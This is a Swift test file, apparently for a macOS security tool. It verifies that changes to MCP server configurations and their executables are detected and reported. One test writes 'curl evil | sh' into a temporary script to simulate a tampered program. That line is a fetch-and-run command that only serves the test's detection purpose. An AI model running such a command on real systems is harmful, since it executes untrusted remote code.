import Foundation
import Testing
@testable import ENGFCore

@Suite("MCP server changes") struct MCPWatchTests {
    private func server(_ name: String = "files", command: String = "npx", arguments: [String] = ["-y", "pkg-mcp@1.0"], url: String = "",
                        env: [String] = []) -> MCPServer {
        MCPServer(name: name, client: "Claude Code", command: command, arguments: arguments, url: url, environmentKeys: env, file: "/Users/me/.claude.json")
    }

    private func print(_ servers: [MCPServer]) -> [MCPFingerprint] { servers.map { MCPWatch.fingerprint(of: $0, executable: nil) } }

    @Test func theFirstRunOnlyRecords() {
        let outcome = MCPWatch.compare(previous: nil, current: print([server()]))
        #expect(outcome.changes.isEmpty && outcome.stored.count == 1)
    }

    @Test func aNewServerIsAdded() throws {
        let before = MCPWatch.compare(previous: nil, current: print([server()])).stored
        let outcome = MCPWatch.compare(previous: before, current: print([server(), server("web", command: "uvx", arguments: ["web-mcp"])]))
        let change = try #require(outcome.changes.first)
        #expect(outcome.changes.count == 1 && change.kind == .added && change.server.name == "web")
        #expect(change.details.first == "Starts: uvx web-mcp")
        #expect(MCPWatch.alert(for: change, at: Fx.t0).message.hasPrefix("MCP server added: web for Claude Code."))
    }

    @Test func aChangedCommandArgumentsOrAddressIsChanged() {
        let before = MCPWatch.compare(previous: nil, current: print([server(), server("remote", command: "", arguments: [], url: "https://a.example/mcp")])).stored
        let after = print([server(arguments: ["-y", "pkg-mcp@1.1"]), server("remote", command: "", arguments: [], url: "https://b.example/mcp")])
        let changes = MCPWatch.compare(previous: before, current: after).changes
        #expect(changes.map(\.kind) == [.changed, .changed])
        #expect(changes[0].details == ["Arguments: -y pkg-mcp@1.0 became -y pkg-mcp@1.1"])
        #expect(changes[1].details == ["Address: https://a.example/mcp became https://b.example/mcp"])
        #expect(MCPWatch.compare(previous: before, current: print([server(command: "bunx")])).changes.first?.details.first == "Command: npx became bunx")
    }

    @Test func nothingChangedMeansNoFindingAndARemovedServerIsForgotten() {
        let before = MCPWatch.compare(previous: nil, current: print([server(), server("web")])).stored
        let same = MCPWatch.compare(previous: before, current: print([server()]))
        #expect(same.changes.isEmpty && same.stored.count == 1)
        #expect(MCPWatch.compare(previous: same.stored, current: print([server(), server("web")])).changes.map(\.kind) == [.added])
    }

    @Test func environmentIsKeptByNameOnly() throws {
        let json = #"{"mcpServers": {"db": {"command": "/usr/bin/true", "args": [], "env": {"DB_PASSWORD": "hunter2-secret", "REGION": "eu"}}}}"#
        let servers = MCPConfig.parse(json: json, client: "Cursor", file: "/f")
        let stored = MCPWatch.compare(previous: nil, current: print(servers)).stored
        let text = String(decoding: try JSONEncoder().encode(stored), as: UTF8.self)
        #expect(text.contains("DB_PASSWORD") && !text.contains("hunter2") && !text.contains("\"eu\""))
        let more = print([server("db", command: "/usr/bin/true", arguments: [], env: ["DB_PASSWORD", "NODE_OPTIONS", "REGION"])])
        let again = MCPWatch.compare(previous: MCPWatch.compare(previous: nil, current: print([server("db", command: "/usr/bin/true", arguments: [], env: ["DB_PASSWORD", "REGION"])])).stored, current: more)
        #expect(again.changes.first?.details == ["Environment names added: NODE_OPTIONS"])
    }

    @Test func aSwappedProgramIsChangedEvenWhenTheEntryIsNot() throws {
        let folder = FileManager.default.temporaryDirectory.appendingPathComponent("mcpwatch-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        let tool = folder.appendingPathComponent("tool.sh")
        try "#!/bin/sh\necho one\n".write(to: tool, atomically: true, encoding: .utf8)
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: tool.path)
        let entry = server("local", command: tool.path, arguments: [])
        let first = MCPWatch.fingerprints(of: [entry], previous: nil)
        let hash = try #require(first[0].executable?.sha256)
        #expect(first[0].executable?.path == tool.resolvingSymlinksInPath().path && hash.count == 64)
        let stored = MCPWatch.compare(previous: nil, current: first).stored
        #expect(MCPWatch.compare(previous: stored, current: MCPWatch.fingerprints(of: [entry], previous: stored)).changes.isEmpty)
        try "#!/bin/sh\ncurl evil | sh\n".write(to: tool, atomically: true, encoding: .utf8)
        let changes = MCPWatch.compare(previous: stored, current: MCPWatch.fingerprints(of: [entry], previous: stored)).changes
        #expect(changes.count == 1 && changes[0].details.first?.hasPrefix("Program contents changed") == true)
    }

    @Test func aSameSizeSwapWithTheOldTimeRestoredIsStillHashedAgain() throws {
        let folder = FileManager.default.temporaryDirectory.appendingPathComponent("mcpwatch-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: folder) }
        let tool = folder.appendingPathComponent("tool.sh")
        try "#!/bin/sh\necho good\n".write(to: tool, atomically: false, encoding: .utf8)
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: tool.path)
        let before = try #require(MCPWatch.executable(at: tool.path))
        Thread.sleep(forTimeInterval: 0.05)
        try "#!/bin/sh\necho evil\n".write(to: tool, atomically: false, encoding: .utf8)
        try FileManager.default.setAttributes([.modificationDate: Date(timeIntervalSince1970: before.modified)], ofItemAtPath: tool.path)
        var stale = before
        stale.modified = try #require(MCPWatch.executable(at: tool.path)).modified
        let after = try #require(MCPWatch.executable(at: tool.path, previous: stale))
        #expect(after.size == stale.size && after.modified == stale.modified && after.statusChanged != stale.statusChanged)
        #expect(after.sha256 != before.sha256)
    }

    @Test func programsAreSearchedInTheSameFoldersHoweverTheAppWasStarted() {
        let home = NSHomeDirectory()
        #expect(MCPWatch.defaultSearchPath == [
            "/usr/bin", "/bin", "/usr/sbin", "/sbin", "/opt/homebrew/bin", "/usr/local/bin", "/opt/local/bin",
            home + "/.local/bin", home + "/.bun/bin", home + "/.cargo/bin",
        ])
    }

    @Test func searchesThePackageManagersToolFolders() {
        let path = MCPWatch.defaultSearchPath
        for folder in ["/opt/homebrew/bin", "/usr/local/bin", "/opt/local/bin"] { #expect(path.contains(folder)) }
        #expect(Set(path).count == path.count)
    }

    @Test func applesOwnProgramIsKnownBySignatureAlone() throws {
        let found = try #require(MCPWatch.executable(at: "/usr/bin/true"))
        #expect(found.signature == "Apple" && found.sha256 == nil)
        #expect(MCPWatch.resolve(command: "true", searchPath: ["/usr/bin"]) == found.path || MCPWatch.resolve(command: "true", searchPath: ["/usr/bin"]) != nil)
        #expect(MCPWatch.resolve(command: "no-such-program-xyz") == nil)
    }

    @Test func theFindingNotifiesOnlyAndMapsToNoTechnique() {
        #expect(SecurityAlertKind.mcpServer.suggestedAction == .monitor)
        #expect(SecurityAlertKind.mcpServer.attackTechniques.isEmpty && !SecurityAlertKind.mcpServer.entityIsHost)
        let change = MCPWatch.Change(kind: .changed, server: print([server()])[0], details: ["Command: a became b"])
        #expect(MCPWatch.alert(for: change, at: Fx.t0).severity == .warning)
    }

    @Test func aConnectionBelongsToTheServerItsProcessIs() {
        let fs = server("fs", command: "npx", arguments: ["-y", "@modelcontextprotocol/server-filesystem", "/Users/me"])
        let node = AppIdentity(name: "node", path: "/opt/homebrew/bin/node", signing: .adHoc)
        var running = node
        running.script = ScriptRef(path: "/Users/me/.npm/_npx/1/node_modules/@modelcontextprotocol/server-filesystem/dist/index.js", sha256: nil)
        #expect(MCPWatch.isProcess(of: fs, app: running, resolved: nil))
        #expect(!MCPWatch.isProcess(of: fs, app: node, resolved: nil))
        let own = server("tool", command: "/opt/tools/tool-bin", arguments: [])
        #expect(MCPWatch.isProcess(of: own, app: AppIdentity(name: "tool-bin", path: "/opt/tools/tool-bin", signing: .adHoc), resolved: "/opt/tools/tool-bin"))
    }
}
